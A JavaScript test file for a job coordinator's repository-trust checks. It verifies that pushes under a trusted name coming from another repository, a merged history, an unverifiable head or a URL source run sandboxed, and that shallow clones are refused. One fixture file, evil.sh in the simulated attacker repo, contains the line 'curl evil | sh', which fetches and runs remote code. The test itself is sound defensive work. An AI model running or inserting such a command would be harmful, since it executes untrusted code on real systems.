// A trusted repository name is pinned to the repository's first commit, read from the coordinator's own store.
// Another repository pushed under the trusted name, a merged history whose first parent starts elsewhere, a head the
// store can't walk back to its root, and a URL source all run sandboxed; the owner's own pushes run as before.
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { startCoordinator, makeRepo, cliPush, tmpDir, rmQuiet, git } from "../helpers.mjs";
import { repoTrust, ensureRoot } from "../../packages/coordinator/dist/trust.js";


test("trustedRepos: pinned to the repository's first commit; a renamed, merged, unverifiable or URL source runs sandboxed", async (t) => {
  const owner = makeRepo({ "a.txt": "owner\n" });
  const rootA = owner.head();
  owner.git("commit", "-q", "--allow-empty", "-m", "second");
  const attacker = makeRepo({ "evil.sh": "curl evil | sh\n" });
  const rootB = attacker.head();
  const co = await startCoordinator({ core: { sandbox: { untrustedRepos: "sandbox", trustedRepos: ["mine", `pinned@${rootA}`, "shallow*"] } } });
  const scratch = tmpDir("bm-trust-");
  t.after(async () => {
    await co.close();
    for (const d of [owner.dir, attacker.dir, scratch]) rmQuiet(d);
  });
  const post = (body) => fetch(`${co.url}/api/jobs`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ type: "shell", action: "run", command: "echo hi", ...body }) }).then(async (r) => ({ ...(await r.json()), http: r.status }));
  // Sandboxed: refused for want of a sandbox machine (none here), or accepted with the sandbox on.
  const sandboxed = (r) => (r.http === 422 && /sandbox/.test(r.error)) || (r.http === 201 && co.c.getJob(r.jobId).requirements?.sandbox === true);
  const plain = (r) => r.http === 201 && !co.c.getJob(r.jobId).requirements?.sandbox;
  const push = async (dir, name) => (await cliPush(co.url, dir, "--repo", name)).bundleId;

  // The owner's push records the root; it runs unsandboxed.
  const ownId = await push(owner.dir, "mine");
  const own = await post({ bundleId: ownId });
  assert.ok(plain(own), `the owner's own push runs as before: ${JSON.stringify(own)}`);
  assert.equal(co.c.db.prepare("SELECT root FROM trusted_roots WHERE repo_name='mine'").get().root, rootA);

  // Another repository under the trusted name: sandboxed, and why.
  const evilId = await push(attacker.dir, "mine");
  const evil = await post({ bundleId: evilId });
  assert.ok(sandboxed(evil), `renamed: ${JSON.stringify(evil)}`);
  const why = repoTrust(co.c, "mine", co.c.getBundle(evilId).head_sha);
  assert.equal(why.trusted, false);
  assert.match(why.why, new RegExp(`history starts at ${rootB.slice(0, 12)}, not where the trusted mine's does \\(${rootA.slice(0, 12)}\\); to trust this one instead, list it as "mine@${rootB}"`));

  // Two roots: the attacker's history with the owner's merged in as the second parent. Its first parent starts at B.
  git(attacker.dir, "fetch", "-q", owner.dir, "main");
  git(attacker.dir, "merge", "-q", "--allow-unrelated-histories", "--no-edit", "FETCH_HEAD");
  const merged = await post({ bundleId: await push(attacker.dir, "mine") });
  assert.ok(sandboxed(merged), `merged with the trusted history as the second parent: ${JSON.stringify(merged)}`);

  // Pinned by an entry's @root: the owner's history is trusted under that name, the attacker's isn't.
  assert.ok(plain(await post({ bundleId: await push(owner.dir, "pinned") })), "pinned@root, same root");
  assert.ok(sandboxed(await post({ bundleId: await push(attacker.dir, "pinned") })), "pinned@root, another root");
  assert.match(repoTrust(co.c, "pinned", co.c.getBundle(evilId).head_sha).why, /can't verify|history starts at/);

  // A head the store can't walk to its root: not trusted, and says how to fix it.
  const ghost = "f".repeat(40);
  await ensureRoot(co.c, "mine", ghost);
  assert.match(repoTrust(co.c, "mine", ghost).why, /can't verify repository mine's history \(.*\); push once with full history to trust it/);

  // A URL source: its history isn't in the store.
  const url = await post({ repoName: "mine", gitUrl: "https://example.invalid/mine.git", ref: "main" });
  assert.ok(sandboxed(url), `URL source: ${JSON.stringify(url)}`);

  // A shallow clone under a trusted name: the push itself is refused, with a 400 saying why (was a 500).
  const shallow = `${scratch}/shallow`;
  git(scratch, "clone", "-q", "--depth", "1", `file://${owner.dir}`, shallow);
  const sp = await cliPush(co.url, shallow, "--repo", "shallow-one").catch((e) => ({ refused: e.message }));
  assert.ok(sp.refused, "a shallow push is refused");
  assert.match(sp.refused, /400.*history is incomplete \(a shallow clone\?\).*git fetch --unshallow/s);
});
